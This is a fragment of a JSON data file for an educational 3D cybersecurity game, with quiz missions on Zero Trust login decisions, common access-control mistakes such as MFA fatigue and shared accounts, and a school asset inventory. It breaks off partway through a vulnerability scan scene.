      "z": -6.45,
      "y0": 6.1,
      "w": 8,
      "h": 0.95,
      "txt0": "NAJD BANK · ZERO TRUST",
      "nolabel": true
     },
     {
      "t": "shield",
      "id": "zt",
      "x": 0,
      "z": -1.2,
      "label": "Zero Trust Gateway",
      "c": "#0ea5e9",
      "s": 1.15
     },
     {
      "t": "cyl",
      "id": "ck1",
      "x": -5.0,
      "z": -3.6,
      "h": 0.9,
      "r0": 0.7,
      "c": "#7c3aed",
      "label": "1 · Identity"
     },
     {
      "t": "cyl",
      "id": "ck2",
      "x": -1.7,
      "z": -4.0,
      "h": 0.9,
      "r0": 0.7,
      "c": "#0891b2",
      "label": "2 · Device health"
     },
     {
      "t": "cyl",
      "id": "ck3",
      "x": 1.7,
      "z": -4.0,
      "h": 0.9,
      "r0": 0.7,
      "c": "#16a34a",
      "label": "3 · Location"
     },
     {
      "t": "cyl",
      "id": "ck4",
      "x": 5.0,
      "z": -3.6,
      "h": 0.9,
      "r0": 0.7,
      "c": "#d97706",
      "label": "4 · Behavior"
     },
     {
      "t": "person",
      "id": "r1",
      "x": -5.4,
      "z": 2.4,
      "c": "#1e3a8a",
      "style": "hijab",
      "hc": "#7c3aed",
      "label": "Request 1 · Sara",
      "r": 0
     },
     {
      "t": "person",
      "id": "r2",
      "x": -1.9,
      "z": 2.4,
      "c": "#1e3a8a",
      "style": "hijab",
      "hc": "#7c3aed",
      "label": "Request 2 · Sara again",
      "r": 0
     },
     {
      "t": "person",
      "id": "r3",
      "x": 1.6,
      "z": 2.4,
      "c": "#334155",
      "style": "hood",
      "label": "Request 3 · unknown tablet",
      "r": 0
     },
     {
      "t": "person",
      "id": "r4",
      "x": 4.3,
      "z": 2.8,
      "c": "#1e3a8a",
      "style": "ghutra",
      "label": "Request 4 · inside",
      "r": 0
     },
     {
      "t": "monitor",
      "id": "iam",
      "x": -7.2,
      "z": -1.2,
      "w": 1.9,
      "label": "IAM",
      "txt": [
       "#b IAM",
       "identity checked"
      ],
      "stitle": "IAM"
     },
     {
      "t": "phone",
      "id": "mfa",
      "x": -7.0,
      "z": 1.4,
      "y": 0,
      "label": "MFA app",
      "txt": [
       "#g 902 417"
      ],
      "stitle": "MFA",
      "timer": true,
      "s": 1.3
     },
     {
      "t": "switch",
      "id": "nac",
      "x": 7.0,
      "z": 4.0,
      "label": "NAC",
      "s": 1.2
     },
     {
      "t": "rack",
      "id": "siem",
      "x": 7.6,
      "z": -1.2,
      "label": "SIEM",
      "s": 0.9
     }
    ],
    "missions": [
     {
      "k": "choose",
      "t": "Decide request 1 — Sara at the branch",
      "sec": "zt",
      "say": "**Step 1.** Click **Request 1**. Sara signs in at the bank branch.",
      "q": "**Request 1.** Sara · password and MFA code correct · bank laptop, all updates, antivirus on · branch location · normal 09:00 behavior. Decision?",
      "opts": [
       "Allow",
       "Ask for extra verification",
       "Block"
      ],
      "ans": 0,
      "bad": {
       "1": "Nothing looks risky, so no extra step is needed.",
       "2": "Everything checks out — blocking her would stop real work."
      },
      "ok": "✅ All four checks are good, so Zero Trust <b>allows</b> the request.",
      "on": "r1",
      "fx": [
       {
        "o": "r1",
        "do": "badge",
        "v": "✔ Allowed",
        "c": "#16a34a"
       },
       {
        "o": "ck1",
        "do": "pulse",
        "v": 1500
       },
       {
        "o": "ck2",
        "do": "pulse",
        "v": 1500
       },
       {
        "o": "ck3",
        "do": "pulse",
        "v": 1500
       },
       {
        "o": "ck4",
        "do": "pulse",
        "v": 1500
       }
      ]
     },
     {
      "k": "choose",
      "t": "Decide request 2 — a second country",
      "sec": "zt",
      "say": "**Step 2.** Click **Request 2**. The same Sara signs in again.",
      "q": "**Request 2.** Sara’s account logs in from **another country** only 5 minutes after the branch login. Password correct. Decision?",
      "opts": [
       "Allow — she is a trusted teller",
       "Allow — the password is correct",
       "Ask for extra verification or block it"
      ],
      "ans": 2,
      "bad": {
       "0": "Zero Trust never trusts because of who someone is.",
       "1": "A correct password is not enough: she cannot be in two countries within minutes."
      },
      "ok": "✅ A second country in minutes breaks the <b>location</b> check — Zero Trust asks for <b>extra verification</b> or <b>blocks</b>.",
      "on": "r2",
      "fx": [
       {
        "o": "r2",
        "do": "badge",
        "v": "⚠ Extra check",
        "c": "#d97706"
       },
       {
        "o": "ck3",
        "do": "pulse",
        "v": 2000
       }
      ]
     },
     {
      "k": "choose",
      "t": "Decide request 3 — a new tablet at night",
      "sec": "zt",
      "say": "**Step 3.** Click **Request 3**. A device the bank has never seen.",
      "q": "**Request 3.** Valid username and password · **unknown tablet** · 2 updates missing, no antivirus · 02:10 AM. Decision?",
      "opts": [
       "Block",
       "Allow, but only for 5 minutes",
       "Allow — the password is right"
      ],
      "ans": 0,
      "bad": {
       "1": "An unhealthy device must not be let in at all.",
       "2": "The device is unhealthy and unknown."
      },
      "ok": "✅ Unknown, unhealthy device at night: the <b>device health</b> check fails — <b>block access</b>.",
      "on": "r3",
      "fx": [
       {
        "o": "r3",
        "do": "badge",
        "v": "✖ Blocked",
        "c": "#dc2626"
       },
       {
        "o": "r3",
        "do": "move",
        "v": [
         3.2,
         5.0
        ]
       },
       {
        "o": "ck2",
        "do": "pulse",
        "v": 2000
       }
      ]
     },
     {
      "k": "choose",
      "t": "Decide request 4 — inside the network",
      "sec": "zt",
      "say": "**Step 4.** Click **Request 4**. This request comes from inside the bank network.",
      "q": "**Request 4.** A bank PC **inside the network** suddenly tries to download 8 GB of customer data. Decision?",
      "opts": [
       "Allow — it is inside the network",
       "Do not trust it just because it is inside — block it",
       "Allow — nobody attacks from inside"
      ],
      "ans": 1,
      "bad": {
       "0": "Zero Trust checks everything, even inside the company network.",
       "2": "Insiders and infected PCs exist."
      },
      "ok": "✅ <b>Never trust, always verify</b> — even inside. The <b>behavior</b> is risky, so access is blocked.",
      "on": "r4",
      "fx": [
       {
        "o": "r4",
        "do": "badge",
        "v": "✖ Blocked",
        "c": "#dc2626"
       },
       {
        "o": "ck4",
        "do": "pulse",
        "v": 2000
       }
      ]
     },
     {
      "k": "choose",
      "t": "Say the Zero Trust idea",
      "sec": "zt",
      "say": "**Step 5.** Click the **Zero Trust Gateway**.",
      "q": "What is the Zero Trust idea?",
      "opts": [
       "Verify only once a year",
       "Never trust, always verify",
       "Trust only managers",
       "Trust everyone inside the network"
      ],
      "ans": 1,
      "bad": {
       "2": "Zero Trust trusts nobody automatically.",
       "3": "That is the old idea Zero Trust replaces."
      },
      "ok": "✅ <b>Zero Trust</b> = <b>never trust, always verify</b>.",
      "on": "zt",
      "fx": [
       {
        "o": "zt",
        "do": "pulse",
        "v": 2000
       }
      ]
     },
     {
      "k": "pick",
      "t": "List what Zero Trust checks",
      "sec": "zt",
      "say": "**Step 6.** Click the **four checks** every login must pass.",
      "on": [
       "ck1",
       "ck2",
       "ck3",
       "ck4"
      ],
      "ok": "✅ Identity, <b>device health</b>, <b>location</b> and <b>behavior</b> are checked on every request.",
      "no": {
       "nac": "NAC is a tool that checks device health, not one of the four checks.",
       "siem": "The SIEM is a tool, not a check."
      }
     },
     {
      "k": "choose",
      "t": "Choose the answer to a risky login",
      "sec": "zt",
      "say": "**Step 7.** Click **Request 2** again. Think about what the system can do when a login looks risky.",
      "q": "A login looks risky. What can Zero Trust do?",
      "opts": [
       "Ask for extra verification or block access completely",
       "Allow it and watch later",
       "Ignore it to save time"
      ],
      "ans": 0,
      "bad": {
       "1": "Zero Trust decides in real time.",
       "2": "Risky logins must not be ignored."
      },
      "ok": "✅ If anything looks risky, the system can ask for <b>extra verification</b> or <b>block access</b>.",
      "on": "r2"
     },
     {
      "k": "pick",
      "t": "Name the tools that work together",
      "sec": "zt",
      "say": "**Step 8.** Four tools make real-time decisions together. Click **IAM, MFA, NAC** and the **SIEM**.",
      "on": [
       "iam",
       "mfa",
       "nac",
       "siem"
      ],
      "ok": "✅ <b>IAM, MFA, NAC and the SIEM</b> work together to make <b>real-time decisions</b> about access.",
      "no": {
       "zt": "The gateway uses these tools — click the tools themselves."
      }
     }
    ]
   },
   "commonMistakes": {
    "title": "Fix the Common Mistakes",
    "q": "Which mistakes make access control tools fail?",
    "guide": "acTools",
    "icon": "🛠️",
    "tag": "NAJD BANK · COMMON MISTAKES",
    "h3": "Najd Bank — security review",
    "story": "The bank has the right tools, but people use them in the wrong way. Find each **mistake** and fix it before an attacker does.",
    "env": {
     "floor": "#dfe5ee",
     "wall": "#cfd9e8",
     "pat": "tile",
     "accent": "#8b0000",
     "win": true
    },
    "props": [
     {
      "t": "sign",
      "id": "sg",
      "x": 0,
      "z": -6.45,
      "y0": 6.1,
      "w": 8,
      "h": 0.95,
      "txt0": "NAJD BANK · SECURITY REVIEW",
      "nolabel": true
     },
     {
      "t": "table",
      "id": "t1",
      "x": -5.4,
      "z": 0.8,
      "w": 2.2,
      "d": 1.3,
      "c": "#cbd5e1",
      "pick": false
     },
     {
      "t": "phone",
      "id": "phone",
      "x": -5.4,
      "z": 0.8,
      "y": 0.84,
      "label": "Sara's phone",
      "txt": [
       "#y Approve sign-in?",
       "#r Request #7",
       "#m (you did not start it)"
      ],
      "stitle": "Authenticator"
     },
     {
      "t": "table",
      "id": "t2",
      "x": -2.4,
      "z": 0.9,
      "w": 1.6,
      "d": 1.1,
      "c": "#cbd5e1",
      "pick": false
     },
     {
      "t": "phone",
      "id": "desk",
      "x": -2.4,
      "z": 0.9,
      "y": 0.84,
      "s": 1.5,
      "label": "Desk phone · fake IT call",
      "txt": [
       "#r ☎ INCOMING CALL",
       "#w \"IT Support\"",
       "#y \"Tell me your",
       "#y MFA code!\""
      ],
      "stitle": "CALL"
     },
     {
      "t": "person",
      "id": "ghost",
      "x": -5.8,
      "z": -3.0,
      "c": "#475569",
      "style": "suit",
      "label": "Khalid · left 6 months ago",
      "r": 10
     },
     {
      "t": "pc",
      "id": "shared",
      "x": 0.2,
      "z": -3.0,
      "label": "Shared teller login",
      "txt": [
       "#b teller-shared",
       "#r Used by 5 people",
       "#m who did what?"
      ],
      "stitle": "LOGIN"
     },
     {
      "t": "person",
      "id": "intern",
      "x": 3.6,
      "z": 0.8,
      "c": "#0ea5e9",
      "style": "hijab",
      "hc": "#be185d",
      "label": "Reem · intern",
      "r": -10
     },
     {
      "t": "pc",
      "id": "iam",
      "x": 3.6,
      "z": -3.0,
      "label": "IAM System",
      "txt": [
       "#b IAM",
       "Khalid: ACTIVE",
       "Reem: ADMINISTRATOR",
       "teller-shared: ACTIVE"
      ],
      "stitle": "IAM"
     },
     {
      "t": "rack",
      "id": "siem",
      "x": 7.4,
      "z": -3.6,
      "label": "SIEM"
     },
     {
      "t": "fw",
      "id": "fw",
      "x": 6.8,
      "z": 0.4,
      "label": "Firewall",
      "s": 0.7
     },
     {
      "t": "box",
      "id": "vpn",
      "x": 5.2,
      "z": 3.2,
      "w": 1.4,
      "h": 1.0,
      "d": 1.0,
      "c": "#0f766e",
      "label": "VPN gateway"
     },
     {
      "t": "board",
      "id": "train",
      "x": -2.4,
      "z": 3.4,
      "label": "Awareness board",
      "w": 3,
      "h": 1.7,
      "txt": [
       "#b KEEP TOOLS WORKING",
       "Update · Review accounts",
       "Logs to the SIEM",
       "Train the users"
      ],
      "stitle": "TRAINING"
     }
    ],
    "missions": [
     {
      "k": "choose",
      "t": "Stop the MFA Fatigue attack on the phone",
      "sec": "mist",
      "say": "**Step 1.** Sara’s phone keeps buzzing with sign-in requests she did not start. Click **Sara’s phone**.",
      "q": "The phone shows its 7th “Approve sign-in?” request. What should Sara do?",
      "opts": [
       "Reject it and report it to IT — she did not start it",
       "Tap Approve to stop the noise",
       "Wait and tap Approve later"
      ],
      "ans": 0,
      "bad": {
       "1": "That is exactly what an MFA Fatigue attacker hopes for.",
       "2": "Never approve a request you did not start."
      },
      "ok": "✅ <b>MFA Fatigue</b>: attackers spam pushes hoping a tired user taps <b>Approve</b>. Reject any request you did not start.",
      "on": "phone",
      "fx": [
       {
        "o": "phone",
        "do": "screen",
        "v": [
         "#g Request REJECTED",
         "#g Reported to IT",
         "#m Attacker blocked"
        ]
       },
       {
        "o": "phone",
        "do": "badge",
        "v": "🛡 Safe",
        "c": "#16a34a"
       }
      ]
     },
     {
      "k": "choose",
      "t": "Handle the fake “IT support” call",
      "sec": "mist",
      "say": "**Step 2.** The **desk phone** is ringing: “This is IT support. Tell me your MFA code!” Click the **desk phone**.",
      "q": "The caller asks for Sara’s one-time code. What do you do?",
      "opts": [
       "Never share the code — hang up and call IT on the official number",
       "Give the code — IT may need it",
       "Give half the code"
      ],
      "ans": 0,
      "bad": {
       "1": "Real IT never asks for your code.",
       "2": "Any part of the code helps the attacker."
      },
      "ok": "✅ A real IT team <b>never asks for a code</b>. Hang up and call the official number.",
      "on": "desk",
      "fx": [
       {
        "o": "desk",
        "do": "badge",
        "v": "☎ Hung up",
        "c": "#16a34a"
       }
      ]
     },
     {
      "k": "choose",
      "t": "Fix the forgotten account",
      "sec": "mist",
      "say": "**Step 3.** **Khalid** left six months ago but his account is still **ACTIVE** in IAM. Click **Khalid**.",
      "q": "What is the right fix for Khalid’s forgotten account?",
      "opts": [
       "Change its colour in the list",
       "Leave it — nobody uses it",
       "Disable it in IAM now and review accounts regularly"
      ],
      "ans": 2,
      "bad": {
       "0": "That fixes nothing.",
       "1": "A forgotten account is an easy entry point for attackers."
      },
      "ok": "✅ <b>Forgotten accounts</b> are entry points. Disable them quickly and review accounts often.",
      "on": "ghost",
      "fx": [
       {
        "o": "ghost",
        "do": "badge",
        "v": "✖ Disabled",
        "c": "#dc2626"
       },
       {
        "o": "ghost",
        "do": "color",
        "v": "#94a3b8"
       },
       {
        "o": "iam",
        "do": "screen",
        "v": [
         "#b IAM",
         "#r Khalid: DISABLED",
         "Reem: ADMINISTRATOR",
         "teller-shared: ACTIVE"
        ]
       }
      ]
     },
     {
      "k": "choose",
      "t": "Fix the shared account",
      "sec": "mist",
      "say": "**Step 4.** Five tellers use one login: **teller-shared**. Click the **shared teller login**.",
      "q": "How do you fix the shared account?",
      "opts": [
       "Give every teller their own named account",
       "Change the password every day",
       "Add a sixth person to it"
      ],
      "ans": 0,
      "bad": {
       "1": "Still five people on one login.",
       "2": "More sharing makes it worse."
      },
      "ok": "✅ One person, one account — so the <b>Audit Log</b> shows who did what.",
      "on": "shared",
      "fx": [
       {
        "o": "shared",
        "do": "screen",
        "v": [
         "#b 5 named accounts",
         "#g sara · omar · ali",
         "#g hana · yusuf",
         "#g each one audited"
        ]
       },
       {
        "o": "iam",
        "do": "screen",
        "v": [
         "#b IAM",
         "#r Khalid: DISABLED",
         "Reem: ADMINISTRATOR",
         "#g teller-shared: REMOVED"
        ]
       }
      ]
     },
     {
      "k": "form",
      "t": "Fix the excessive permissions",
      "sec": "mist",
      "say": "**Step 5.** **Reem**, a bank intern, has the **Administrator** role. Click **Reem** and change what she needs.",
      "fields": [
       {
        "id": "r",
        "l": "Reem’s role",
        "opts": [
         "Auditor Role",
         "Teller Role",
         "Administrator Role (keep)"
        ],
        "ans": 1,
        "hint": "An intern needs only what the job needs."
       },
       {
        "id": "p",
        "l": "Rule to apply",
        "opts": [
         "Equal privilege for all",
         "Least Privilege",
         "Most privilege"
        ],
        "ans": 1,
        "hint": "Give only the rights needed."
       }
      ],
      "ok": "✅ <b>Least Privilege</b>: Reem now has only the rights her work needs. A stolen intern account is much less dangerous.",
      "on": "intern",
      "fx": [
       {
        "o": "intern",
        "do": "badge",
        "v": "Role: Teller",
        "c": "#2563eb"
       },
       {
        "o": "iam",
        "do": "screen",
        "v": [
         "#b IAM",
         "#r Khalid: DISABLED",
         "#g Reem: TELLER",
         "#g teller-shared: REMOVED"
        ]
       }
      ]
     },
     {
      "k": "pick",
      "t": "Send every tool’s logs to the SIEM",
      "sec": "eff",
      "say": "**Step 6.** Logs must flow to one place. Click the **IAM**, the **Firewall** and the **VPN gateway** to send their logs to the **SIEM**.",
      "on": [
       "iam",
       "fw",
       "vpn"
      ],
      "ok": "✅ Logs from every tool go to the <b>SIEM</b>, so one team sees the full picture.",
      "no": {
       "phone": "The phone is not a tool that sends logs here."
      },
      "pfx": {
       "iam": {
        "o": "k1",
        "do": "show"
       },
       "fw": {
        "o": "k2",
        "do": "show"
       },
       "vpn": {
        "o": "k3",
        "do": "show"
       }
      }
     },
     {
      "k": "choose",
      "t": "Say why shared accounts are a mistake",
      "sec": "mist",
      "say": "**Step 7.** Click the **shared teller login** again.",
      "q": "Why are shared accounts a mistake?",
      "opts": [
       "They cost more money",
       "The Audit Log cannot show who actually did an action",
       "They make computers slower"
      ],
      "ans": 1,
      "bad": {
       "0": "The problem is accountability.",
       "2": "Not the reason."
      },
      "ok": "✅ With a shared login, <b>the Audit Log cannot show who did what</b>.",
      "on": "shared"
     },
     {
      "k": "choose",
      "t": "Say the Least Privilege rule",
      "sec": "mist",
      "say": "**Step 8.** Click **Reem**.",
      "q": "What is the Least Privilege rule?",
      "opts": [
       "Give users only the rights they need",
       "Give everyone administrator rights",
       "Give nobody any rights"
      ],
      "ans": 0,
      "bad": {
       "1": "That breaks the rule.",
       "2": "Then nobody can work."
      },
      "ok": "✅ <b>Least Privilege</b>: only the rights needed for the job.",
      "on": "intern"
     },
     {
      "k": "choose",
      "t": "Say what keeps tools working",
      "sec": "eff",
      "say": "**Step 9.** Click the **Awareness board**.",
      "q": "What keeps access control tools working well?",
      "opts": [
       "Updates, regular account reviews, and security awareness training",
       "Setting them up once and forgetting",
       "Buying one more tool"
      ],
      "ans": 0,
      "bad": {
       "1": "Tools must stay up to date and be reviewed.",
       "2": "Tools fail when they are misused or out of date."
      },
      "ok": "✅ Tools only work well when <b>configured correctly, kept up to date</b>, reviewed, and when users get <b>security awareness</b> training.",
      "on": "train"
     }
    ],
    "links": [
     {
      "id": "k1",
      "a": "iam",
      "b": "siem",
      "c": "#38bdf8",
      "hidden": true,
      "arc": 1.0
     },
     {
      "id": "k2",
      "a": "fw",
      "b": "siem",
      "c": "#38bdf8",
      "hidden": true,
      "arc": 0.8
     },
     {
      "id": "k3",
      "a": "vpn",
      "b": "siem",
      "c": "#38bdf8",
      "hidden": true,
      "arc": 1.5
     }
    ]
   },
   "assetInv": {
    "title": "Asset Inventory Walk",
    "q": "What does the school own, and what is it worth?",
    "guide": "assessId",
    "icon": "🗂️",
    "tag": "GREENFIELD ACADEMY · SERVER ROOM",
    "h3": "Greenfield Academy — server room",
    "story": "You are the **new IT manager** at Greenfield Academy. On your first day you walk through the **server room**, list what the school owns, and notice a **small unknown device** plugged into the network.",
    "env": {
     "floor": "#1e293b",
     "wall": "#1f2f4a",
     "pat": "grid",
     "night": true,
     "accent": "#22c55e"
    },
    "props": [
     {
      "t": "sign",
      "id": "sg",
      "x": 0,
      "z": -6.45,
      "y0": 6.1,
      "w": 8.5,
      "h": 0.95,
      "txt0": "GREENFIELD ACADEMY · SERVER ROOM",
      "nolabel": true
     },
     {
      "t": "router",
      "id": "router",
      "x": -6.0,
      "z": -3.6,
      "label": "Router",
      "s": 1.3
     },
     {
      "t": "switch",
      "id": "sw",
      "x": -3.2,
      "z": -3.6,
      "label": "Switch"
     },
     {
      "t": "fw",
      "id": "fw",
      "x": -0.4,
      "z": -3.6,
      "label": "Firewall",
      "s": 0.8
     },
     {
      "t": "server",
      "id": "web",
      "x": 2.2,
      "z": -3.6,
      "label": "Web Server"
     },
     {
      "t": "db",
      "id": "db",
      "x": 4.6,
      "z": -3.6,
      "label": "Student Database",
      "s": 0.9
     },
     {
      "t": "wifi",
      "id": "ap",
      "x": 7.0,
      "z": -3.6,
      "label": "Wi-Fi Access Point",
      "s": 0.8
     },
     {
      "t": "box",
      "id": "unk",
      "x": -1.6,
      "z": -0.6,
      "w": 0.8,
      "h": 0.5,
      "d": 0.6,
      "c": "#475569",
      "label": "??? Unknown device",
      "ls": 1.0
     },
     {
      "t": "pc",
      "id": "invpc",
      "x": -5.4,
      "z": 0.8,
      "label": "Inventory list",
      "txt": [
       "#b ASSET INVENTORY",
       "#m Device   Owner   Where  Value",
       "#m (empty)"
      ],
      "stitle": "INVENTORY"
     },
     {
      "t": "monitor",
      "id": "sb",
      "x": 3.2,
      "z": 0.0,
      "w": 2.6,
      "label": "Smart board",
      "txt": [
       "#b SMART BOARD",
       "Class 7B timetable"
      ],
      "stitle": "SMART BOARD",
      "theme": {
       "bg": "#0b3d2e",
       "bar": "#15803d"
      }
     },
     {
      "t": "printer",
      "id": "pr",
      "x": 6.4,
      "z": 1.2,
      "label": "Printer"
     },
     {
      "t": "person",
      "id": "me",
      "x": 0.2,
      "z": 2.4,
      "c": "#be185d",
      "style": "hijab",
      "hc": "#7c3aed",
      "label": "You · new IT manager",
      "r": 0
     },
     {
      "t": "board",
      "id": "kinds",
      "x": -2.4,
      "z": 3.6,
      "label": "Kinds of asset",
      "w": 3.2,
      "h": 1.7,
      "txt": [
       "#b WHAT IS AN ASSET?",
       "Devices · Programs",
       "Data sets"
      ],
      "stitle": "ASSETS"
     },
     {
      "t": "board",
      "id": "valb",
      "x": 3.4,
      "z": 3.8,
      "label": "Value board",
      "w": 3.2,
      "h": 1.7,
      "txt": [
       "#r Critical · would stop school",
       "#y Important · serious",
       "#g Low · little harm"
      ],
      "stitle": "VALUE"
     },
     {
      "t": "plant",
      "id": "pl",
      "x": 8.2,
      "z": 3
     }
    ],
    "missions": [
     {
      "k": "pick",
      "t": "Find all 6 network devices in the room",
      "sec": "inv",
      "say": "**Step 1.** Walk through the server room. Click the **six network devices**: router, switch, firewall, web server, student database and Wi-Fi access point.",
      "on": [
       "router",
       "sw",
       "fw",
       "web",
       "db",
       "ap"
      ],
      "ok": "✅ Six devices found. An <b>Asset Inventory</b> lists <b>every device, program and data set</b> the school owns.",
      "no": {
       "pr": "A printer is an asset, but it is not one of the six network devices in this room.",
       "sb": "The smart board is an asset, but not a network device here.",
       "unk": "Do not touch the unknown device yet — it is not one of the six."
      }
     },
     {
      "k": "choose",
      "t": "Decide what to do with the unknown device",
      "sec": "inv",
      "say": "**Step 2.** A **small unknown device** is plugged into the network. Click it.",
      "q": "Nobody knows what this device is. What do you do?",
      "opts": [
       "Ignore it — it is small",
       "Leave it unlisted",
       "Add it to the inventory as unknown, find its owner, and check it",
       "Unplug it and throw it away"
      ],
      "ans": 2,
      "bad": {
       "0": "Unknown devices are Shadow IT — an easy entry point for attackers.",
       "1": "You cannot protect what you do not know about.",
       "3": "You must find out what it is first — it may be needed, and it is evidence."
      },
      "ok": "✅ <b>Shadow IT</b> is often unpatched. Record it, find its owner, then decide to keep, secure or remove it.",
      "on": "unk",
      "fx": [
       {
        "o": "unk",
        "do": "badge",
        "v": "⚠ Shadow IT",
        "c": "#d97706"
       },
       {
        "o": "invpc",
        "do": "screen",
        "v": [
         "#b ASSET INVENTORY",
         "#m Router  IT  Server  ?",
         "#y Unknown box  ?  Rack  ?"
        ]
       }
      ]
     },
     {
      "k": "form",
      "t": "Record the Student Database in the inventory",
      "sec": "inv",
      "say": "**Step 3.** Click the **Student Database** and record it: an owner, a location and a value.",
      "fields": [
       {
        "id": "o",
        "l": "Owner",
        "opts": [
         "Nobody",
         "A student",
         "IT Manager"
        ],
        "ans": 2,
        "hint": "Every asset needs an owner."
       },
       {
        "id": "l",
        "l": "Location",
        "opts": [
         "Staff room",
         "Server room",
         "Unknown"
        ],
        "ans": 1,
        "hint": "It is in this room."
       },
       {
        "id": "v",
        "l": "Value",
        "opts": [
         "Low",
         "Critical",
         "Important"
        ],
        "ans": 1,
        "hint": "The student database would stop the school or harm people if lost."
       }
      ],
      "ok": "✅ Owner, location and value recorded. The student database is a <b>Critical</b> asset.",
      "on": "db",
      "fx": [
       {
        "o": "db",
        "do": "badge",
        "v": "Critical",
        "c": "#dc2626"
       },
       {
        "o": "invpc",
        "do": "screen",
        "v": [
         "#b ASSET INVENTORY",
         "#r Student DB  IT Mgr  Server room  CRITICAL"
        ]
       }
      ]
     },
     {
      "k": "form",
      "t": "Record the Web Server in the inventory",
      "sec": "inv",
      "say": "**Step 4.** Click the **Web Server** and record it.",
      "fields": [
       {
        "id": "o",
        "l": "Owner",
        "opts": [
         "Nobody",
         "A teacher",
         "IT Manager"
        ],
        "ans": 2,
        "hint": "Every asset needs an owner."
       },
       {
        "id": "l",
        "l": "Location",
        "opts": [
         "Library",
         "Server room",
         "Unknown"
        ],
        "ans": 1,
        "hint": "It is in this room."
       },
       {
        "id": "v",
        "l": "Value",
        "opts": [
         "Low",
         "Important",
         "Critical"
        ],
        "ans": 1,
        "hint": "A web server causes serious problems if lost, but it is not the student database."
       }
      ],
      "ok": "✅ The <b>Web Server</b> is an <b>Important</b> asset.",
      "on": "web",
      "fx": [
       {
        "o": "web",
        "do": "badge",
        "v": "Important",
        "c": "#d97706"
       },
       {
        "o": "invpc",
        "do": "screen",
        "v": [
         "#b ASSET INVENTORY",
         "#r Student DB  CRITICAL",
         "#y Web Server  IMPORTANT"
        ]
       }
      ]
     },
     {
      "k": "sort",
      "t": "Sort the assets by value: Critical, Important, Low",
      "sec": "value",
      "say": "**Step 5.** Click each asset and give it a **value**: **Critical**, **Important** or **Low**.",
      "buckets": [
       {
        "l": "Critical",
        "c": "#dc2626"
       },
       {
        "l": "Important",
        "c": "#d97706"
       },
       {
        "l": "Low",
        "c": "#16a34a"
       }
      ],
      "items": [
       {
        "o": "db",
        "txt": "Student Database",
        "b": 0,
        "why": "It would stop the school or harm people if lost."
       },
       {
        "o": "web",
        "txt": "Web Server",
        "b": 1,
        "why": "Losing it causes serious problems."
       },
       {
        "o": "sb",
        "txt": "Smart board",
        "b": 2,
        "why": "Losing it causes little harm."
       },
       {
        "o": "pr",
        "txt": "Printer",
        "b": 2,
        "why": "A printer is easy to replace."
       }
      ],
      "ok": "✅ <b>Value</b> tells the team where to look first.",
      "hint": "Ask: how much harm if it were lost?"
     },
     {
      "k": "choose",
      "t": "Name what a good inventory entry has",
      "sec": "inv",
      "say": "**Step 6.** Click the **Inventory list** screen.",
      "q": "Which three details should every asset in the inventory have?",
      "opts": [
       "Colour, weight and price of the box",
       "Brand, shape and noise",
       "Password, nickname and age",
       "Owner, Location and Value"
      ],
      "ans": 3,
      "bad": {
       "0": "Those details do not help protect the asset.",
       "2": "Never store passwords in an inventory."
      },
      "ok": "✅ A good entry has an <b>Owner</b>, a <b>Location</b> and a <b>Value</b>.",
      "on": "invpc"
     },
     {
      "k": "choose",
      "t": "Name the kinds of asset",
      "sec": "inv",
      "say": "**Step 7.** Click the **Kinds of asset** board.",
      "q": "An asset inventory lists every…",
      "opts": [
       "Desk and chair",
       "Pencil and ruler",
       "Device, program and data set",
       "Teacher and student"
      ],
      "ans": 2,
      "bad": {
       "0": "Furniture is not what the IT inventory is about.",
       "3": "People are important but this inventory lists devices, programs and data."
      },
      "ok": "✅ Devices, programs and <b>data sets</b> are the kinds of asset.",
      "on": "kinds"
     },
     {
      "k": "choose",
      "t": "Say why we rank assets by value",
      "sec": "value",
      "say": "**Step 8.** Click the **Value board**.",
      "q": "Why do we rank assets by value?",
      "opts": [
       "To choose the prettiest device",
       "To make the list longer",
       "Value tells the team where to look first",
       "To buy more printers"
      ],
      "ans": 2,
      "bad": {
       "0": "Value means the harm if it is lost.",
       "1": "The point is to decide priorities."
      },
      "ok": "✅ A <b>Critical</b> asset needs protection first; a Low asset can wait.",
      "on": "valb"
     }
    ]
   },
   "vulnScan": {
    "title": "Vulnerability Scan",
    "q": "How do we find weaknesses with a scanner?",
    "guide": "assessId",
    "icon": "🔍",
    "tag": "GREENFIELD ACADEMY · SCAN",
    "h3": "Greenfield Academy — vulnerability scan",
    "story": "With **permission**, the IT manager runs a **vulnerability scanner** on the school network: first a **Network Scan**, then a deep **Host Scan** of the web server.",
    "env": {
     "floor": "#1e293b",
     "wall": "#1f2f4a",
     "pat": "grid",
     "night": true,
     "accent": "#22c55e"
    },
    "props": [
     {
      "t": "sign",
      "id": "sg",
      "x": 0,
      "z": -6.45,
      "y0": 6.1,
      "w": 8.5,
      "h": 0.95,
      "txt0": "GREENFIELD ACADEMY · SCAN",
      "nolabel": true
     },
     {
      "t": "pc",
      "id": "scanpc",
      "x": -5.8,
      "z": -3.2,
      "label": "Vulnerability Scanner",
      "txt": [
       "#g Scanner ready",
       "#m scan network",
       "#m scan host web-server"
      ],
      "stitle": "SCANNER",
      "theme": {
       "bg": "#020617",
       "bar": "#14532d"
      }
     },
     {
      "t": "server",
      "id": "web",
      "x": -2.2,
      "z": -3.6,
      "label": "Web Server"
     },
     {
      "t": "db",
      "id": "db",
      "x": 0.6,
      "z": -3.6,
      "label": "Student Database",
      "s": 0.85
     },
     {
      "t": "router",
      "id": "router",
      "x": 3.4,
      "z": -3.4,
      "label": "Router",
      "s": 1.2
     },
     {
      "t": "wifi",
      "id": "ap",
      "x": 6.4,
      "z": -3.6,
      "label": "School Wi-Fi",
      "s": 0.8
     },
     {
      "t": "table",
      "id": "ft",
      "x": -3.4,
      "z": 1.0,
      "w": 8.8,
      "d": 1.2,
      "c": "#cbd5e1",
      "pick": false
     },
     {
      "t": "doc",
      "id": "f1",
      "x": -6.4,
      "z": 1.0,
      "y0": 2.15,
      "label": "Finding 1",
      "hc": "#dc2626",
      "txt": "Finding 1\nWeb software is 14 months old. Updates are missing.",
      "w": 1.4,
      "h": 1.8
     },
     {
      "t": "doc",
      "id": "f2",
      "x": -4.6,
      "z": 1.0,
      "y0": 2.15,
      "label": "Finding 2",
      "hc": "#d97706",
      "txt": "Finding 2\nPort 23 (Telnet) is open to the network.",
      "w": 1.4,
      "h": 1.8
     },
     {
      "t": "doc",
      "id": "f3",
      "x": -2.8,
      "z": 1.0,
      "y0": 2.15,
      "label": "Finding 3",
      "hc": "#7c3aed",
      "txt": "Finding 3\nThe admin password is still the default one.",
      "w": 1.4,
      "h": 1.8
     },
